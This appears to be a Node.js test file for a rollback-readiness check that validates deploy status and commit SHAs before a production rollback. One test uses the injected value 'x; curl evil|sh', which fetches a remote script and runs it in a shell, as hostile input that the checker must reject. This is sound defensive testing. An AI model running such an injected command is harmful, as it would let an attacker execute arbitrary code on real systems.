import { test } from "node:test";
import assert from "node:assert/strict";
import { assessRollback } from "../scripts/rollback-readiness.mjs";
const MAIN = "a".repeat(40), GOOD = "b".repeat(40);
const base = { mainSha: MAIN, previousGoodSha: GOOD,
  lastDeploy: { conclusion: "success", sha: MAIN, runId: 1 },
  previousGoodDeploy: { conclusion: "success", sha: GOOD, runId: 0 },
  liveBuildId: "x1", expectedBuildId: "x1", smokeAssetsMatch: true };
test("healthy production with valid target: both true, range recovery, no shell command", () => {
  const r = assessRollback(base);
  assert.equal(r.productionHealthy, true); assert.equal(r.rollbackReady, true);
  assert.match(r.recovery, new RegExp(`${GOOD}\\.\\.${MAIN}`));
  assert.equal("revertCommand" in r, false);
});
test("failed deploy with valid target: unhealthy but rollback-ready", () => {
  const r = assessRollback({ ...base, lastDeploy: { conclusion: "failure", sha: MAIN }, liveBuildId: "old", smokeAssetsMatch: false });
  assert.equal(r.productionHealthy, false); assert.equal(r.rollbackReady, true);
});
test("hostile, short, missing, or main-equal SHAs rejected", () => {
  for (const bad of ["x; curl evil|sh", "abc1234", undefined, MAIN]) {
    const r = assessRollback({ ...base, previousGoodSha: bad });
    assert.equal(r.rollbackReady, false, String(bad)); assert.equal(r.recovery, null);
  }
  assert.equal(assessRollback({ ...base, mainSha: undefined }).rollbackReady, false);
});
test("target without its own successful deploy is not rollback-ready", () => {
  assert.equal(assessRollback({ ...base, previousGoodDeploy: { conclusion: "failure", sha: GOOD } }).rollbackReady, false);
  assert.equal(assessRollback({ ...base, previousGoodDeploy: undefined }).rollbackReady, false);
});
